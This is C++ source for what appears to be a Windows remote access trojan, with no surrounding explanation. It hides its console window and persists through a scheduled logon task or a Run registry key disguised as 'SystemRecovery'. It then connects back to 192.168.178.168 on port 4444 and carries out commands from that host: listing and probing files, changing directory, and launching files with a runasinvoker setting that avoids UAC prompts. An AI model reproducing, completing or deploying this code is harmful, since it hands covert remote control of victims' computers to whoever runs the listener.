
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iostream>
#include <filesystem>
#include <string>
#include <windows.h>


#pragma comment(lib, "ws2_32.lib")
namespace fs = std::filesystem;

std::string expand_user(const std::string& path) {
	if (!path.empty() && path[0] == '~') {
	#if defined(_WIN32) || defined(_WIN64)
		char* buffer = nullptr;
		size_t len = 0;
		if (_dupenv_s(&buffer, &len, "USERPROFILE") == 0 && buffer != nullptr) {
			std::string home(buffer);
			free(buffer);
			return home + path.substr(1);
		}
	#else
		const char* home = getenv("HOME");
		if (home) {
			return std::string(home) + path.substr(1);
		}
	#endif
	}

	return path;
	
}

int hide_console() {
	HWND hwndconsole = GetConsoleWindow();
	ShowWindow(hwndconsole, SW_HIDE);
	return 0;

}

int startup_task() {
	system("schtasks /Create /SC ONLOGON /TN MyTask /TR \"C:\\Windows\\System32\\notepad.exe\" /RL HIGHEST");
	std::cout << "succesfully, autostart now via task schedular";
	return 0;
}

int startup() {
	HKEY hKey;
	const char* path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
	const char* valueName = "SystemRecovery";
	const char* file_path = "C:\\Windows\\Helper.exe";

	if (RegOpenKeyExA(HKEY_CURRENT_USER, path, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {

		if (RegSetValueExA(hKey, valueName, 0, REG_SZ, (const BYTE*)file_path, strlen(file_path) + 1) == ERROR_SUCCESS) {
			std::cout << "Registry eintrag erstellt" << std::endl;
		}
		else {
			std::cout << "Error while creating registry" << std::endl;
		}
		RegCloseKey(hKey);
	}
	else {
		std::cerr << "Error while opening registry key";
	}

	return 0;
}



int connect() {
	WSADATA wsadata;
	if (WSAStartup(MAKEWORD(2, 2), &wsadata) != 0) {
		std::cerr << "WsaStartup failed\n";
		return 1;
	}
	SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

	if (sock == INVALID_SOCKET) {
		std::cerr << "socket creation failed";
		WSACleanup();
		return 1;
	}

	sockaddr_in server;
	server.sin_family = AF_INET;
	server.sin_port = htons(4444);

	inet_pton(AF_INET, "192.168.178.168", &server.sin_addr);

	if (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
		std::cerr << "Socket Connection failed";
		closesocket(sock);
		WSACleanup();
		return 1;
	}
	std::cout << "Succesfully connected\n";
	return sock;
}

int main() {
	hide_console();
	int result = startup_task();
	if (result != 0) {
		startup();
	}
	SOCKET sock = connect();
	char buffer[1024];
	while (true) {
		int ReceivedBytes = recv(sock, buffer, sizeof(buffer) - 1, 0);
		if (ReceivedBytes <= 0) {
			std::cout << "connection closed or connection error ";
			break;
		}
		buffer[ReceivedBytes] = '\0';
		std::string command(buffer);
		std::cout << "command: " << command;

		if (command._Starts_with("exit")) {
			closesocket(sock);
			WSACleanup();
			return 0;
		}
		else if (command._Starts_with("check")) {
			size_t spacePos = command.find(' ');
			if (spacePos != std::string::npos) {
				std::string filename = command.substr(spacePos + 1);
				std::cout << "filename: " << filename << " checking...\n";
				if (fs::exists(filename)) {
					std::string msg = filename + " exists\n";
					int BytesSend = send(sock, msg.c_str(), msg.size(), 0);

				}
			}
		}
		else if (command._Starts_with("cd")) {
			size_t spacePos = command.find(' ');
			if (spacePos != std::string::npos) {
				std::string path = command.substr(spacePos + 1);
				if (path._Starts_with("~")) {
					path = expand_user(path);
					if (fs::exists(path)) {
						fs::current_path(path);
						std::string msg = "changed path";
						int BytesSend = send(sock, msg.c_str(), msg.size(), 0);
					}
					else {
						std::string msg = "Path doesnt exist";
					}
				}
				else {
					if (fs::exists(path)) {
						fs::current_path(path);
						std::string msg = "changed path";
						int BytesSend = send(sock, msg.c_str(), msg.size(), 0);

					}
					else {
						std::string msg = "path doesnt exist";
						int BytesSend = send(sock, msg.c_str(), msg.size(), 0);
					}
				

				}
			}

		}
		
		else if (command._Starts_with("ls")) {
			for (auto& entry : fs::directory_iterator(fs::current_path())) {
				std::string filename = entry.path().filename().string();
				filename += "\n";
				int BytesSend = send(sock, filename.c_str(), filename.size(), 0);
				if (BytesSend == SOCKET_ERROR) {
					break;
				}
			}
		}
		else if (command._Starts_with("byp")) {
			size_t spacePos = command.find(' ');
			if (spacePos != std::string::npos) {
				std::string file = command.substr(spacePos + 1);
				if (fs::exists(file)) {
					std::string cmd = "cmd /min /C \"set __COMPAT_LAYER=runasinvoker && start \"\" \"" + file + "\"\"";
					system(cmd.c_str());
				}
			}
		}

		else {
			std::string msg = "Not a valid command";
			int BytesSend = send(sock, msg.c_str(), msg.size(), 0);
		}
		

	}
}